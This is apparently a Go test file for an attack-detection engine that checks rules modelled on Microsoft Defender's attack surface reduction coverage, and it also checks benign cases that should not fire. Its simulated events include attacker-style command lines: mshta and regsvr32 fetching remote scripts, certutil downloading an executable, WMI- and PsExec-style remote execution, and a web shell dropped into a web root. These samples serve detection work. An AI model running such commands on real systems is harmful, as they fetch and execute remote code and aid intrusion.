package ioa

import (
	"testing"
)

// The chains that cover Microsoft Defender's attack surface reduction rules
// (docs/operations/ioa.md "ASR coverage").

const (
	excel   = `C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE`
	reader  = `C:\Program Files\Adobe\Acrobat DC\Acrobat\Acrobat.exe`
	wmiprv  = `C:\Windows\System32\wbem\WmiPrvSE.exe`
	psexesv = `C:\Windows\PSEXESVC.exe`
	cmdExe  = `C:\Windows\System32\cmd.exe`
	mshta   = `C:\Windows\System32\mshta.exe`
	w3wp    = `C:\Windows\System32\inetsrv\w3wp.exe`
	svchost = `C:\Windows\System32\svchost.exe`
)

func only(t *testing.T, h *harness, want string) {
	t.Helper()
	if got := h.rules(); len(got) != 1 || got[0] != want {
		t.Fatalf("rules = %v, want [%s]", got, want)
	}
}

func none(t *testing.T, h *harness) {
	t.Helper()
	if got := h.rules(); len(got) != 0 {
		t.Fatalf("rules = %v, want none", got)
	}
}

func TestReaderStartsALauncher(t *testing.T) {
	h := newHarness(t, "windows")
	h.feed(winProc(100, 50, reader, reader+` C:\Users\alice\Downloads\inv.pdf`, expl))
	h.feed(winProc(200, 100, mshta, `mshta http://x/a.hta`, reader))
	only(t, h, "ioa_reader_child")
	// the reader's own helpers are not launchers
	h2 := newHarness(t, "windows")
	h2.feed(winProc(100, 50, reader, reader, expl))
	h2.feed(winProc(200, 100, `C:\Program Files\Adobe\Acrobat DC\Acrobat\AcroCEF\AcroCEF.exe`, "AcroCEF.exe", reader))
	none(t, h2)
}

func TestOfficeStartsALauncher(t *testing.T) {
	h := newHarness(t, "windows")
	h.feed(winProc(100, 50, excel, excel, expl))
	h.feed(winProc(200, 100, `C:\Windows\System32\regsvr32.exe`, `regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll`, excel))
	only(t, h, "ioa_office_child_launcher")
	// cmd.exe alone is left to the internet chain (macros run it every day)
	h2 := newHarness(t, "windows")
	h2.feed(winProc(100, 50, excel, excel, expl))
	h2.feed(winProc(200, 100, cmdExe, `cmd /c copy a b`, excel))
	none(t, h2)
	// a grandchild is not Office's own child
	h3 := newHarness(t, "windows")
	h3.feed(winProc(100, 50, excel, excel, expl))
	h3.feed(winProc(200, 100, cmdExe, `cmd /c x`, excel))
	h3.feed(winProc(300, 200, mshta, `mshta x`, cmdExe))
	none(t, h3)
}

func TestOfficeWritesAProgramToAUserFolder(t *testing.T) {
	h := newHarness(t, "windows")
	h.feed(winProc(100, 50, word, word, expl))
	h.feed(winFile(100, word, `C:\Users\alice\AppData\Roaming\upd.dll`))
	only(t, h, "ioa_office_writes_program")
	h2 := newHarness(t, "windows")
	h2.feed(winProc(100, 50, word, word, expl))
	h2.feed(winFile(100, word, `C:\Users\alice\AppData\Local\Temp\~WRS0001.tmp`))
	h2.feed(winFile(100, word, `C:\Users\alice\Documents\report.docx`))
	none(t, h2)
}

func TestOfficeInjects(t *testing.T) {
	h := newHarness(t, "windows")
	h.feed(winProc(100, 50, word, word, expl))
	h.feed(winAccess(100, word, 700, `C:\Windows\System32\rundll32.exe`, "0x1F0FFF"))
	only(t, h, "ioa_office_injection")
	// opening its own kind (another Word window) for reading is not injection
	h2 := newHarness(t, "windows")
	h2.feed(winProc(100, 50, word, word, expl))
	h2.feed(winAccess(100, word, 701, word, "0x1F0FFF"))
	h2.feed(winAccess(100, word, 702, `C:\Windows\System32\rundll32.exe`, "0x1410"))
	none(t, h2)
}

func TestWMIAndPsExecStartPrograms(t *testing.T) {
	h := newHarness(t, "windows")
	h.feed(winProc(100, 50, wmiprv, "wmiprvse.exe -Embedding", svchost))
	h.feed(winProc(200, 100, cmdExe, `cmd.exe /Q /c whoami 1> \\127.0.0.1\ADMIN$\__1700000000 2>&1`, wmiprv))
	only(t, h, "ioa_wmi_child")
	h2 := newHarness(t, "windows")
	h2.feed(winProc(100, 50, psexesv, psexesv, `C:\Windows\System32\services.exe`))
	h2.feed(winProc(200, 100, ps, `powershell -c whoami`, psexesv))
	only(t, h2, "ioa_psexec_child")
	h3 := newHarness(t, "windows")
	h3.feed(winProc(100, 50, psexesv, psexesv, `C:\Windows\System32\services.exe`))
	h3.feed(winProc(200, 100, `C:\Windows\System32\conhost.exe`, `conhost.exe 0xffffffff`, psexesv))
	none(t, h3)
}

func TestCopiedSystemTool(t *testing.T) {
	h := newHarness(t, "windows")
	fake := `C:\Users\Public\certutil.exe`
	h.feed(winProc(100, 50, fake, fake+` -urlcache -f http://x/a a.exe`, cmdExe))
	h.feed(winNet(100, fake, "203.0.113.5"))
	only(t, h, "ioa_copied_system_tool")
	// the real one does not count
	h2 := newHarness(t, "windows")
	real := `C:\Windows\System32\certutil.exe`
	h2.feed(winProc(100, 50, real, real, cmdExe))
	h2.feed(winNet(100, real, "203.0.113.5"))
	h2.feed(winProc(101, 50, fake, fake, cmdExe)) // a copy that does nothing
	none(t, h2)
}

func TestWebServerWritesAServerScript(t *testing.T) {
	h := newHarness(t, "windows")
	h.feed(winProc(100, 50, w3wp, "w3wp.exe -ap DefaultAppPool", svchost))
	h.feed(winFile(100, w3wp, `C:\inetpub\wwwroot\aspnet_client\shell.aspx`))
	only(t, h, "ioa_webserver_writes_script")
	h2 := newHarness(t, "linux")
	h2.feed(linExec(10, 1, "/usr/sbin/php-fpm8.2", "php-fpm: pool www", "/usr/lib/systemd/systemd", 33))
	h2.feed(linFile(10, 1, "/usr/sbin/php-fpm8.2", "/var/www/html/uploads/x.php"))
	only(t, h2, "ioa_webserver_writes_script")
	// WordPress updating itself writes PHP under upgrade folders
	h3 := newHarness(t, "linux")
	h3.feed(linExec(10, 1, "/usr/sbin/php-fpm8.2", "php-fpm: pool www", "/usr/lib/systemd/systemd", 33))
	h3.feed(linFile(10, 1, "/usr/sbin/php-fpm8.2", "/var/www/html/wp-content/upgrade/akismet/akismet.php"))
	h3.feed(linFile(10, 1, "/usr/sbin/php-fpm8.2", "/var/www/html/wp-content/cache/page.html"))
	none(t, h3)
}
